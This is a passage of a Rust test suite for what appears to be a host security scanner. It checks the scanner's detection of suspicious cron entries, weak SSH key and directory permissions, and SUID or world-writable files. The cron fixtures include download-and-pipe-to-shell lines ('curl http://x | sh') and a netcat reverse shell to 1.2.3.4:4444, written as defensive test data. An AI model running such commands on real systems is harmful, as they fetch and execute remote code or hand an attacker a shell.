        let f = cron_finding(&entries).expect("必须报");
        assert!(f.detail.contains("13 行"), "{}", f.detail);
        assert_eq!(f.evidence.len(), 10, "evidence 最多 10 条");
        // 第一行同时命中 curl / | bash / chmod +x，也只能产生一条证据
        assert_eq!(
            f.evidence
                .iter()
                .filter(|e| e.contains("crontab:1:"))
                .count(),
            1,
            "{:?}",
            f.evidence
        );
    }

    #[test]
    fn long_line_is_truncated_to_200_chars_and_line_number_is_exact() {
        let root = TempCronRoot::new();
        let long = format!("wget http://x/{}", "a".repeat(300));
        root.file("etc/crontab", &format!("\n\n0 0 * * * root {long}\n"));

        let f = cron_finding(&read_cron(root.path())).expect("超长行也必须命中");
        let (_, shown) = f.evidence[0]
            .split_once(":3: ")
            .expect("evidence 必须带准确行号");
        assert_eq!(shown.chars().count(), 200, "单行原文截 200 字符");
        assert!(shown.starts_with("0 0 * * * root wget http://x/"));
    }

    #[test]
    fn cron_finding_keeps_existing_findings_intact() {
        let s = ssh_of(&[(MAIN, "PermitRootLogin yes\nPasswordAuthentication yes\n")]);
        let mut findings = build_findings(&s, &[], &no_firewall(), &[]);
        let before: Vec<&str> = findings.iter().map(|f| f.id).collect();
        assert_eq!(before, vec!["ssh-root-password", "no-firewall"]);

        let root = TempCronRoot::new();
        root.file("etc/crontab", "* * * * * root curl http://x | sh\n");
        if let Some(cron) = cron_finding(&read_cron(root.path())) {
            findings.push(cron);
        }
        findings.sort_by_key(|f| f.severity.rank());

        let after: Vec<&str> = findings.iter().map(|f| f.id).collect();
        assert_eq!(
            after,
            vec!["ssh-root-password", "no-firewall", "cron-suspicious"],
            "追加 cron 不能改变既有 findings 的内容与相对顺序"
        );
    }

    #[test]
    fn rsync_and_truncate_are_not_netcat() {
        // `ncat` 曾经按裸子串匹配，rsync / truncate 都会被当成反弹 shell 工具。
        assert!(!cron_line_has_netcat("rsync -a /data /backup"));
        assert!(!cron_line_has_netcat("truncate -s 0 /tmp/x"));
        assert!(!cron_line_has_netcat("sync"));

        let root = TempCronRoot::new();
        // 注意：`/tmp/` 本身是任务书 §2 的独立特征，所以 finding 级断言
        // 用 /var/log 路径，避免与「临时目录执行」混淆。
        root.file(
            "etc/crontab",
            "0 2 * * * root rsync -a /data /backup\n\
             0 3 * * * root truncate -s 0 /var/log/app.log\n",
        );
        assert!(cron_finding(&read_cron(root.path())).is_none());
    }

    #[test]
    fn reboot_netcat_reverse_shell_is_reported() {
        assert!(cron_line_has_netcat(
            "@reboot /usr/bin/nc -e /bin/sh 1.2.3.4 4444"
        ));

        let root = TempCronRoot::new();
        root.file(
            "etc/crontab",
            "@reboot nc -e /bin/sh 1.2.3.4 4444\n@reboot ncat -lvp 4444\n",
        );
        let f = cron_finding(&read_cron(root.path())).expect("nc / ncat 反弹 shell 必须报");
        assert_eq!(
            f.detail,
            "在 1 个 cron 文件里发现 2 行包含下载/解码/反弹 shell 等特征。"
        );
        assert!(
            f.evidence[0].contains("nc -e /bin/sh 1.2.3.4 4444"),
            "{:?}",
            f.evidence
        );
        assert!(f.evidence[1].contains("ncat -lvp 4444"), "{:?}", f.evidence);
    }

    // --- SSH 密钥 / 目录权限 ---

    #[cfg(unix)]
    static SSH_TMP_SEQ: AtomicUsize = AtomicUsize::new(0);

    /// 每个测试一个独立的临时根，等价于生产上的 `/`。
    /// SSH 与文件权限测试共用。
    #[cfg(unix)]
    struct TempRoot {
        path: PathBuf,
    }

    #[cfg(unix)]
    impl TempRoot {
        fn new() -> Self {
            let seq = SSH_TMP_SEQ.fetch_add(1, Ordering::Relaxed);
            let path =
                std::env::temp_dir().join(format!("zaobot-ssh-test-{}-{seq}", std::process::id()));
            let _ = std::fs::remove_dir_all(&path);
            std::fs::create_dir_all(&path).expect("创建临时根");
            Self { path }
        }

        fn path(&self) -> &Path {
            &self.path
        }

        /// 建目录并显式设权限：umask 会把请求的 0700 改成别的。
        fn dir(&self, rel: &str, mode: u32) -> &Self {
            let path = self.path.join(rel);
            std::fs::create_dir_all(&path).expect("创建临时目录");
            set_mode(&path, mode);
            self
        }

        fn write(&self, rel: &str, text: &str, mode: u32) -> &Self {
            let path = self.path.join(rel);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).expect("创建父目录");
            }
            std::fs::write(&path, text).expect("写测试文件");
            set_mode(&path, mode);
            self
        }

        /// `target` 是绝对路径：软链要指向临时根里的真实位置。
        fn symlink(&self, rel: &str, target: &Path) -> &Self {
            let path = self.path.join(rel);
            if let Some(parent) = path.parent() {
                std::fs::create_dir_all(parent).expect("创建父目录");
            }
            std::os::unix::fs::symlink(target, &path).expect("创建软链");
            self
        }

        /// 写一份最小 passwd：`(用户名, uid, home)`。
        fn passwd(&self, users: &[(&str, u32, &str)]) -> &Self {
            let mut text = String::new();
            for (name, uid, home) in users {
                text.push_str(&format!("{name}:x:{uid}:{uid}:{name}:{home}:/bin/bash\n"));
            }
            self.write("etc/passwd", &text, 0o644)
        }
    }

    #[cfg(unix)]
    impl Drop for TempRoot {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.path);
        }
    }

    #[cfg(unix)]
    fn set_mode(path: &Path, mode: u32) {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode))
            .expect("设置测试权限");
    }

    #[cfg(unix)]
    fn file_uid(path: &Path) -> u32 {
        use std::os::unix::fs::MetadataExt;
        std::fs::metadata(path).expect("读测试文件元数据").uid()
    }

    #[cfg(unix)]
    fn issue_for<'a>(issues: &'a [KeyIssue], needle: &str) -> &'a KeyIssue {
        issues
            .iter()
            .find(|i| i.path.contains(needle))
            .unwrap_or_else(|| panic!("没有 {needle} 的问题：{issues:?}"))
    }

    #[cfg(unix)]
    #[test]
    fn ssh_private_key_readable_by_group_or_other_is_high() {
        let root = TempRoot::new();
        root.dir("root/.ssh", 0o700);
        root.write("root/.ssh/id_ed25519", "not a real key", 0o644);
        let uid = file_uid(&root.path().join("root/.ssh/id_ed25519"));
        root.passwd(&[("root", uid, "/root")]);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        let issue = issue_for(&issues, "root/.ssh/id_ed25519");
        assert_eq!(issue.severity, Severity::High);

        let f = key_permissions_finding(&issues).expect("私钥 0644 必须产生 finding");
        assert_eq!(f.id, "ssh-key-permissions");
        assert_eq!(f.severity, Severity::High);
        assert!(f.detail.contains("1 处权限/属主问题"), "{}", f.detail);
        assert!(f.detail.contains("1 处高风险"), "{}", f.detail);
        assert!(
            f.evidence
                .iter()
                .any(|e| e.contains("root/.ssh/id_ed25519") && e.contains("组/其他可读")),
            "{:?}",
            f.evidence
        );
    }

    #[cfg(unix)]
    #[test]
    fn authorized_keys_group_or_other_writable_is_medium() {
        let root = TempRoot::new();
        root.dir("home/alice/.ssh", 0o700);
        root.write(
            "home/alice/.ssh/authorized_keys",
            "ssh-ed25519 AAAA test",
            0o666,
        );
        let uid = file_uid(&root.path().join("home/alice/.ssh/authorized_keys"));
        root.passwd(&[("alice", uid, "/home/alice")]);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        let issue = issue_for(&issues, "authorized_keys");
        assert_eq!(issue.severity, Severity::Medium);
        assert!(
            issue.reasons.iter().any(|r| r.contains("组/其他可写")),
            "{:?}",
            issue.reasons
        );

        let f = key_permissions_finding(&issues).expect("authorized_keys 0666 必须报");
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.detail.contains("0 处高风险"), "{}", f.detail);
    }

    #[cfg(unix)]
    #[test]
    fn ssh_dir_group_or_other_writable_is_medium() {
        let root = TempRoot::new();
        root.dir("home/bob/.ssh", 0o777);
        let uid = file_uid(&root.path().join("home/bob/.ssh"));
        root.passwd(&[("bob", uid, "/home/bob")]);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with(".ssh"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::Medium);
        assert!(
            issues[0].reasons.iter().any(|r| r.contains("组/其他可写")),
            "{:?}",
            issues[0].reasons
        );
        assert_eq!(
            key_permissions_finding(&issues).map(|f| f.severity),
            Some(Severity::Medium)
        );
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_ssh_paths_are_medium_and_not_followed() {
        let root = TempRoot::new();
        // 目标目录里有 0644 私钥与 0666 authorized_keys：如果跟随，会报 High/可写。
        root.dir("outside/keys", 0o700);
        root.write("outside/keys/id_rsa", "x", 0o644);
        root.write("outside/authorized_keys", "x", 0o666);

        root.dir("home/carol", 0o755);
        root.symlink("home/carol/.ssh", &root.path().join("outside/keys"));
        root.dir("home/dave/.ssh", 0o700);
        root.symlink(
            "home/dave/.ssh/authorized_keys",
            &root.path().join("outside/authorized_keys"),
        );

        let uid = file_uid(&root.path().join("home/dave/.ssh"));
        root.passwd(&[("carol", uid, "/home/carol"), ("dave", uid, "/home/dave")]);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 2, "{issues:?}");
        assert!(issues.iter().all(|i| i.severity == Severity::Medium));
        assert!(
            issues
                .iter()
                .any(|i| i.path.ends_with("carol/.ssh") && i.reasons[0].contains("软链")),
            "{issues:?}"
        );
        assert!(
            issues
                .iter()
                .any(|i| i.path.ends_with("authorized_keys") && i.reasons[0].contains("软链")),
            "{issues:?}"
        );
        // 没有跟随进外面的 0644 私钥
        assert!(
            !issues.iter().any(|i| i.path.contains("id_rsa")),
            "{issues:?}"
        );
        assert_eq!(
            key_permissions_finding(&issues).map(|f| f.severity),
            Some(Severity::Medium)
        );
    }

    #[cfg(unix)]
    #[test]
    fn host_private_key_readable_by_group_or_other_is_high() {
        let root = TempRoot::new();
        root.dir("etc/ssh", 0o755);
        root.write("etc/ssh/ssh_host_ed25519_key", "x", 0o644);
        // .pub 与 0600 的宿主私钥都不能进 finding
        root.write("etc/ssh/ssh_host_ed25519_key.pub", "x", 0o644);
        root.write("etc/ssh/ssh_host_rsa_key", "x", 0o600);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(
            issues[0].path.ends_with("ssh_host_ed25519_key"),
            "{}",
            issues[0].path
        );
        assert_eq!(issues[0].severity, Severity::High);
        assert!(
            issues[0].reasons.iter().any(|r| r.contains("组/其他可读")),
            "{:?}",
            issues[0].reasons
        );
        assert_eq!(
            key_permissions_finding(&issues).map(|f| f.severity),
            Some(Severity::High)
        );
    }

    #[cfg(unix)]
    #[test]
    fn clean_key_permissions_produce_no_finding() {
        let root = TempRoot::new();
        root.dir("root/.ssh", 0o700);
        root.write("root/.ssh/id_ed25519", "", 0o600);
        root.write("root/.ssh/id_ed25519.pub", "", 0o644);
        root.write("root/.ssh/authorized_keys", "", 0o600);
        root.write("root/.ssh/known_hosts", "", 0o644);
        let uid = file_uid(&root.path().join("root/.ssh/id_ed25519"));

        root.dir("home/alice/.ssh", 0o700);
        root.write("home/alice/.ssh/id_rsa", "", 0o600);
        // 0644 但组/其他不可写是允许的
        root.write("home/alice/.ssh/authorized_keys", "", 0o644);
        root.write("home/alice/.ssh/config", "", 0o644);

        root.dir("etc/ssh", 0o755);
        root.write("etc/ssh/ssh_host_rsa_key", "", 0o600);

        root.passwd(&[("root", uid, "/root"), ("alice", uid, "/home/alice")]);

        let issues = scan_ssh_key_files(root.path());
        assert!(issues.is_empty(), "{issues:?}");
        assert!(key_permissions_finding(&issues).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn owner_mismatch_with_passwd_is_medium() {
        let root = TempRoot::new();
        root.dir("home/eve/.ssh", 0o700);
        root.write("home/eve/.ssh/id_ed25519", "", 0o600);
        let actual = file_uid(&root.path().join("home/eve/.ssh/id_ed25519"));
        assert_ne!(actual, 0, "该测试需要以非 root 用户运行 cargo test");
        let other = actual.checked_add(1).expect("uid 溢出");
        root.passwd(&[("eve", other, "/home/eve")]);

        let issues = scan_ssh_key_files(root.path());
        // .ssh 目录与私钥都属于当前 uid，和 passwd 里的 other 不一致。
        assert_eq!(issues.len(), 2, "{issues:?}");
        assert!(issues.iter().all(|i| i.severity == Severity::Medium));
        let key = issue_for(&issues, "id_ed25519");
        assert!(
            key.reasons
                .iter()
                .any(|r| r.contains("属主 uid") && r.contains(&other.to_string())),
            "{:?}",
            key.reasons
        );

        let f = key_permissions_finding(&issues).expect("属主不匹配必须报");
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.detail.contains("0 处高风险"), "{}", f.detail);
    }

    #[cfg(unix)]
    #[test]
    fn missing_or_bad_passwd_and_missing_dirs_are_skipped() {
        let root = TempRoot::new();
        root.dir("root/.ssh", 0o700);
        root.write("root/.ssh/id_rsa", "", 0o640);
        // 坏行：字段不够 / uid 非数字 / home 是相对路径
        root.write(
            "etc/passwd",
            "garbage\nbad:x:notauid:0:bad:/root:/bin/sh\nrel:x:1000:1000::relative:/bin/sh\n",
            0o644,
        );

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert_eq!(issues[0].severity, Severity::High);
        // 映射不到就不猜属主：证据里只有权限，没有「属主」
        assert!(
            issues[0].reasons.iter().all(|r| !r.contains("属主")),
            "{:?}",
            issues[0].reasons
        );

        // 整个根不存在：空结果，不 panic
        assert!(scan_ssh_key_files(Path::new("/definitely-not-here-zaobot-ssh")).is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn one_file_with_mode_and_owner_problems_is_one_issue() {
        let root = TempRoot::new();
        root.dir("home/frank/.ssh", 0o700);
        root.write("home/frank/.ssh/authorized_keys", "", 0o666);
        let actual = file_uid(&root.path().join("home/frank/.ssh/authorized_keys"));
        assert_ne!(actual, 0, "该测试需要以非 root 用户运行 cargo test");
        let other = actual.checked_add(1).expect("uid 溢出");
        root.passwd(&[("frank", other, "/home/frank")]);

        let issues = scan_ssh_key_files(root.path());
        let key = issue_for(&issues, "authorized_keys");
        assert_eq!(
            key.reasons.len(),
            2,
            "同一文件的问题合并成一条 evidence：{:?}",
            key.reasons
        );
        assert!(key.reasons.iter().any(|r| r.contains("可写")));
        assert!(key.reasons.iter().any(|r| r.contains("属主")));

        let evidence = key_permissions_finding(&issues).expect("必须报").evidence;
        assert!(
            evidence
                .iter()
                .any(|e| e.contains("authorized_keys") && e.contains("可写") && e.contains("属主")),
            "{evidence:?}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn key_evidence_is_capped_at_ten_but_detail_counts_all() {
        let root = TempRoot::new();
        root.dir("home/gina/.ssh", 0o700);
        for i in 0..12 {
            root.write(&format!("home/gina/.ssh/id_test{i:02}"), "", 0o644);
        }
        let uid = file_uid(&root.path().join("home/gina/.ssh/id_test00"));
        root.passwd(&[("gina", uid, "/home/gina")]);

        let issues = scan_ssh_key_files(root.path());
        assert_eq!(issues.len(), 12, "{issues:?}");
        let f = key_permissions_finding(&issues).expect("必须报");
        assert!(f.detail.contains("12 处权限/属主问题"), "{}", f.detail);
        assert!(f.detail.contains("12 处高风险"), "{}", f.detail);
        assert_eq!(f.evidence.len(), 10, "evidence 最多 10 条");
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_home_directory_is_not_scanned() {
        let root = TempRoot::new();
        root.dir("outside/.ssh", 0o700);
        root.write("outside/.ssh/id_rsa", "", 0o644);
        root.passwd(&[("ghost", 0, "/home/ghost")]);
        // /home/ghost 是指向 /home 之外的软链：不能跟过去
        root.symlink("home/ghost", &root.path().join("outside"));

        let issues = scan_ssh_key_files(root.path());
        assert!(issues.is_empty(), "软链 home 不能被跟随：{issues:?}");
    }

    #[cfg(unix)]
    #[test]
    fn at_most_two_hundred_entries_per_ssh_dir_are_scanned() {
        let root = TempRoot::new();
        root.dir("home/hank/.ssh", 0o700);
        for i in 0..MAX_SSH_ENTRIES + 5 {
            root.write(&format!("home/hank/.ssh/id_test{i:03}"), "", 0o644);
        }
        let uid = file_uid(&root.path().join("home/hank/.ssh/id_test000"));
        root.passwd(&[("hank", uid, "/home/hank")]);

        assert_eq!(
            scan_ssh_key_files(root.path()).len(),
            MAX_SSH_ENTRIES,
            "每个目录最多读 {} 个条目",
            MAX_SSH_ENTRIES
        );
    }

    // --- /etc 与临时目录的权限 ---

    /// 权限明确的基线：/etc 与三个临时目录都正常。
    /// 测试机 umask 可能把 create_dir_all 建出的父目录变成 0777，
    /// 不显式设一遍会污染「/etc 是否世界可写」的断言。
    #[cfg(unix)]
    fn fs_baseline() -> TempRoot {
        let root = TempRoot::new();
        root.dir("etc", 0o755);
        root.dir("tmp", 0o1777);
        root.dir("var/tmp", 0o1777);
        root.dir("dev/shm", 0o1777);
        root
    }

    #[cfg(unix)]
    #[test]
    fn etc_world_writable_file_is_high() {
        let root = fs_baseline();
        root.write("etc/world", "x", 0o666);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with("etc/world"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::High);

        let f = fs_permissions_finding(&issues).expect("0666 文件必须产生 finding");
        assert_eq!(f.id, "fs-permissions");
        assert_eq!(f.title, "发现危险的权限设置");
        assert_eq!(f.severity, Severity::High);
        assert_eq!(f.detail, "发现 1 处权限问题，其中 1 处高风险。");
        assert!(
            f.evidence
                .iter()
                .any(|e| e.contains("etc/world") && e.contains("其他用户可写")),
            "{:?}",
            f.evidence
        );
    }

    #[cfg(unix)]
    #[test]
    fn etc_world_writable_directory_is_high() {
        let root = fs_baseline();
        root.dir("etc/dir", 0o777);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with("etc/dir"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::High);
        assert!(
            issues[0].reasons[0].contains("目录对其他用户可写"),
            "{:?}",
            issues[0].reasons
        );
        assert_eq!(
            fs_permissions_finding(&issues).map(|f| f.severity),
            Some(Severity::High)
        );
    }

    #[cfg(unix)]
    #[test]
    fn etc_suid_file_is_high() {
        let root = fs_baseline();
        root.write("etc/suid", "x", 0o4755);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with("etc/suid"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::High);
        assert!(
            issues[0].reasons.iter().any(|r| r.contains("SUID")),
            "{:?}",
            issues[0].reasons
        );

        let f = fs_permissions_finding(&issues).expect("SUID 文件必须报");
        assert_eq!(f.severity, Severity::High);
        assert!(
            f.evidence[0].contains("etc/suid") && f.evidence[0].contains("SUID"),
            "{:?}",
            f.evidence
        );
    }

    #[cfg(unix)]
    #[test]
    fn tmp_without_sticky_is_medium_and_sticky_removes_it() {
        let root = TempRoot::new();
        root.dir("tmp", 0o777);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with("tmp"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::Medium);
        assert!(
            issues[0].reasons[0].contains("sticky"),
            "{:?}",
            issues[0].reasons
        );

        let f = fs_permissions_finding(&issues).expect("缺 sticky 必须报");
        assert_eq!(f.severity, Severity::Medium);
        assert!(f.detail.contains("0 处高风险"), "{}", f.detail);

        // 改回 1777 后同一份扫描不再有问题
        set_mode(&root.path().join("tmp"), 0o1777);
        assert!(scan_fs_permissions(root.path()).is_empty());
        assert!(fs_permissions_finding(&[]).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn tmp_suid_payload_is_high() {
        let root = fs_baseline();
        root.write("tmp/payload", "x", 0o4755);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(
            issues[0].path.ends_with("tmp/payload"),
            "{}",
            issues[0].path
        );
        assert_eq!(issues[0].severity, Severity::High);

        let f = fs_permissions_finding(&issues).expect("临时目录里的 SUID 必须报");
        assert_eq!(f.severity, Severity::High);
        assert!(f.evidence[0].contains("SUID"), "{:?}", f.evidence);
    }

    #[cfg(unix)]
    #[test]
    fn var_tmp_and_dev_shm_are_scanned_and_missing_dirs_are_skipped() {
        // 只建 var/tmp：/tmp 与 /dev/shm 不存在必须静默跳过
        let root = TempRoot::new();
        root.dir("var/tmp", 0o777);
        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(issues[0].path.ends_with("var/tmp"), "{}", issues[0].path);
        assert_eq!(issues[0].severity, Severity::Medium);

        // /dev/shm 里的 SUID+SGID 文件同样要报；根目录 1777 本身不报
        let root = fs_baseline();
        root.write("dev/shm/evil", "x", 0o6755);
        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert!(
            issues[0].path.ends_with("dev/shm/evil"),
            "{}",
            issues[0].path
        );
        assert_eq!(issues[0].severity, Severity::High);
        assert!(
            issues[0]
                .reasons
                .iter()
                .any(|r| r.contains("SUID") && r.contains("SGID")),
            "{:?}",
            issues[0].reasons
        );

        // 整个根都不存在：空结果，不 panic
        assert!(scan_fs_permissions(Path::new("/definitely-not-here-zaobot-fs")).is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn symlinks_are_not_followed() {
        let root = fs_baseline();
        // /etc、/tmp 之外的世界可写文件与 SUID 文件：通过软链指进来，不能报
        root.write("outside/world", "x", 0o666);
        root.write("outside/suid", "x", 0o4755);
        root.dir("outside/dir", 0o755);
        root.write("outside/dir/world", "x", 0o666);
        root.symlink("etc/link", &root.path().join("outside/world"));
        root.symlink("etc/linkdir", &root.path().join("outside/dir"));
        root.symlink("tmp/link", &root.path().join("outside/suid"));

        let issues = scan_fs_permissions(root.path());
        assert!(issues.is_empty(), "软链不能被跟随：{issues:?}");
        assert!(fs_permissions_finding(&issues).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn clean_permissions_produce_no_finding() {
        let root = fs_baseline();
        root.write("etc/conf", "x", 0o644);
        root.dir("etc/sub", 0o755);
        root.write("etc/sub/nested", "x", 0o640);
        root.write("etc/exec", "x", 0o755);
        root.write("tmp/data", "x", 0o644);
        root.dir("tmp/sub", 0o755);
        root.write("tmp/sub/data", "x", 0o600);
        root.write("var/tmp/data", "x", 0o644);
        root.write("dev/shm/data", "x", 0o644);

        let issues = scan_fs_permissions(root.path());
        assert!(issues.is_empty(), "{issues:?}");
        assert!(fs_permissions_finding(&issues).is_none());
    }

    #[cfg(unix)]
    #[test]
    fn etc_scan_stops_at_two_thousand_entries() {
        let root = fs_baseline();
        root.dir("etc/many", 0o755);
        for i in 0..MAX_ETC_ENTRIES + 5 {
            root.write(&format!("etc/many/w{i:04}"), "x", 0o666);
        }

        let issues = scan_fs_permissions(root.path());
        assert!(!issues.is_empty());
        assert!(
            issues.len() <= MAX_ETC_ENTRIES,
            "条目上限没起作用：{}",
            issues.len()
        );
        assert!(issues.iter().all(|i| i.severity == Severity::High));
        // 条目很多时生成 finding 也不能 panic；evidence 仍受上限约束
        let f = fs_permissions_finding(&issues).expect("必须报");
        assert!(f.evidence.len() <= FS_EVIDENCE_LIMIT);
    }

    #[cfg(unix)]
    #[test]
    fn tmp_scan_is_limited_to_two_levels_and_two_hundred_entries() {
        let root = fs_baseline();
        // 第 1 层目录里的 205 个 SUID 文件：每个目录只取 200 条
        root.dir("tmp/sub1", 0o755);
        for i in 0..MAX_TMP_ENTRIES + 5 {
            root.write(&format!("tmp/sub1/p{i:03}"), "x", 0o4755);
        }
        // 第 3 层（/tmp/sub2/deep/payload）不在扫描范围
        root.dir("tmp/sub2/deep", 0o755);
        root.write("tmp/sub2/deep/payload", "x", 0o4755);

        let issues = scan_fs_permissions(root.path());
        assert!(
            issues.iter().all(|i| !i.path.contains("deep/payload")),
            "第 3 层不能扫：{issues:?}"
        );
        assert_eq!(issues.len(), MAX_TMP_ENTRIES, "{:?}", issues.first());
        assert!(issues.iter().all(|i| i.severity == Severity::High));
    }

    #[cfg(unix)]
    #[test]
    fn one_path_with_multiple_problems_is_one_evidence() {
        let root = fs_baseline();
        // 世界可写 + SUID + SGID：三条问题，同一路径只能算一条 evidence
        root.write("etc/both", "x", 0o6666);

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 1, "{issues:?}");
        assert_eq!(issues[0].reasons.len(), 2, "{:?}", issues[0].reasons);

        let f = fs_permissions_finding(&issues).expect("必须报");
        assert_eq!(f.evidence.len(), 1, "{:?}", f.evidence);
        assert!(
            f.evidence[0].contains("其他用户可写") && f.evidence[0].contains("SUID"),
            "{:?}",
            f.evidence
        );
    }

    #[cfg(unix)]
    #[test]
    fn fs_evidence_is_capped_at_ten_but_detail_counts_all() {
        let root = fs_baseline();
        for i in 0..12 {
            root.write(&format!("etc/world{i:02}"), "x", 0o666);
        }

        let issues = scan_fs_permissions(root.path());
        assert_eq!(issues.len(), 12, "{issues:?}");
        let f = fs_permissions_finding(&issues).expect("必须报");
        assert!(f.detail.contains("12 处权限问题"), "{}", f.detail);
        assert!(f.detail.contains("12 处高风险"), "{}", f.detail);
        assert_eq!(f.evidence.len(), 10, "evidence 最多 10 条");
    }

    // --- 手动实跑 ---

    /// 真实机器上的完整扫描，打印 JSON 供人工核对。
    /// 不打进常规测试：结果取决于跑测试的机器，不能当断言。
    #[tokio::test]
    #[ignore = "需要真实机器：读 /etc/ssh 并执行 ss/ufw，手工核对时用 --ignored 跑"]
    async fn dumps_report_on_this_machine() {
        let report = scan(Arc::new(zaobot_tools::SystemRunner::new())).await;
        let json = serde_json::to_string_pretty(&report).unwrap_or_default();
        println!("{json}");
    }

    /// 只读地看一眼这台机器上的容器端口，以及「防火墙已启用」时这条判据
    /// 会长什么样。**不改机器的防火墙状态**——为了看一条 finding 去开 ufw，
    /// 在别人的机器上是不可接受的操作。
    #[tokio::test]
    #[ignore = "需要真实机器与 docker：手工核对 evidence 时用 --ignored 跑"]
    async fn dumps_docker_bypass_on_this_machine() {
        let runner: Arc<dyn CommandRunner> = Arc::new(zaobot_tools::SystemRunner::new());
        let exposed = docker_exposed_ports(&runner).await;
        println!("发布到所有网卡的容器：{} 个", exposed.len());
        for (name, ports) in &exposed {
            println!("{name}: {ports}");
        }

        let ssh = read_ssh(&RealFs);
        let f = build_findings(&ssh, &[], &firewall_on(), &exposed);
        match f.iter().find(|x| x.id == "docker-port-bypass") {
            Some(x) => {
                println!("--- docker-port-bypass ---");
                println!("{}", x.detail);
                for e in &x.evidence {
                    println!("evidence: {e}");
                }
            }
            None => println!("（没有 exposed 端口，判据不报）"),
        }

        // 这台机器实际的防火墙结论，用来对照「为什么现在没报这条」
        let fw = read_firewall(&runner).await;
        println!(
            "真实防火墙：kind={} enabled={} summary={}",
            fw.kind, fw.enabled, fw.summary
        );
    }
}
